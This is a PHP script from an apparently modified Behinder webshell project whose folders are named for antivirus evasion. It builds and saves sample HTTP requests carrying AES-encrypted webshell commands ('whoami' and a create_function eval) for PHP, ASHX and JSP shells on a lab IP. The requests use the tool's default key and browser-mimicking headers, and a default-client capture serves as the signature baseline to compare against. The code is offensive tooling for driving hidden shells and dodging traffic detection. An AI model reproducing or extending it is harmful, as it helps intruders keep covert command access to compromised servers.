<?php
require_once __DIR__ . "/browser_headers.php";
// 流量特征审计 — 请求文本样本导出（不发真实请求，按客户端发送代码原样构造）
// 输出: 免杀记录\流量层\请求文本样本\<name>.txt（方法行 + 头 + body 前缀 500B）
$outDir = "D:\\冰蝎二开\\免杀记录\\流量层\\请求文本样本";
@mkdir($outDir, 0777, true);
$key = substr(md5("rebeyond"), 0, 16);
$ziv = str_repeat(chr(0), 16);

function dump_req(string $name, string $method, string $url, array $headers, string $body) {
    global $outDir;
    $u = parse_url($url);
    $host = $u['host'] . (isset($u['port']) ? ':' . $u['port'] : '');
    $path = isset($u['path']) ? $u['path'] : '/';
    $lines = array("$method $path HTTP/1.1");
    $lines[] = "Host: $host";
    foreach ($headers as $v) { $lines[] = $v; }
    $lines[] = "Content-Length: " . strlen($body);
    $text = implode("\r\n", $lines) . "\r\n\r\n" . substr($body, 0, 500);
    file_put_contents("$outDir\\$name.txt", $text);
    echo "$name OK (" . strlen($body) . "B body)\n";
}

// ① PHP 通杀马（kaba2_php.php form 模式）：d=urlencode(base64(AES)) + PHP 默认 UA
$code = "echo 'AUDIT';";
$enc = base64_encode(openssl_encrypt("create_function|" . $code, "AES-128-CBC", $key, OPENSSL_RAW_DATA, $ziv));
dump_req("php_a_round2", "POST", "http://192.168.142.140:8085/a_round2_form.php",
    browser_headers("xhr", "http://192.168.142.140:8085/a_round2_form.php", "application/x-www-form-urlencoded; charset=UTF-8"),
    "d=" . urlencode($enc));

// ② ashx 命令壳（d_send.php）：raw 密文 + PHP 默认 UA
$enc2 = openssl_encrypt("whoami", "AES-128-CBC", $key, OPENSSL_RAW_DATA, $key);
dump_req("ashx_d3_cmd", "POST", "http://192.168.142.140/vmtest/d3.ashx",
    browser_headers("xhr", "http://192.168.142.140/vmtest/d3.ashx", "application/octet-stream"),
    $enc2);

// ③ JSP 命令壳（c6e_send.php）：base64(AES) body + PHP 默认 UA
$enc3 = base64_encode(openssl_encrypt("whoami", "AES-128-CBC", $key, OPENSSL_RAW_DATA, $ziv));
dump_req("jsp_c6e_cmd", "POST", "http://192.168.142.140:8080/c6e_cmd_encresp.jsp",
    browser_headers("xhr", "http://192.168.142.140:8080/c6e_cmd_encresp.jsp", "application/x-www-form-urlencoded; charset=UTF-8"),
    $enc3);

// ④ 冰蝎 GUI（对照样本——用户抓包还原的默认形态，已知特征基线）
dump_req("gui_baseline_sample12", "POST", "http://192.168.142.140/vmtest/sample12_php_varfunc.php",
    array(
        "Accept: application/json, text/javascript, */*; q=0.01",
        "Accept-Language: zh-CN,zh;q=0.9,en-US;q=0.8,en;q=0.7",
        "Content-type: application/x-www-form-urlencoded",
        "Referer: http://192.168.142.140/z6/LOQULO2SPVGVFP.php",
        "User-Agent: Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_6) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/84.0.4147.125 Safari/537.36",
        "Connection: keep-alive",
        "Accept-Encoding: gzip, deflate, br",
        "Cookie: PHPSESSID=r4el1kh8no9bf172d1qi8du5pi",
    ),
    str_repeat("3Mn1yNMtoZViV5wotQHPJtwwj0F4b2lyToNK7LfdUnN7zmyQFfx/zaiGwUHg+8Sl", 8) . "3Mn1y==");
echo "ALL-DONE\n";
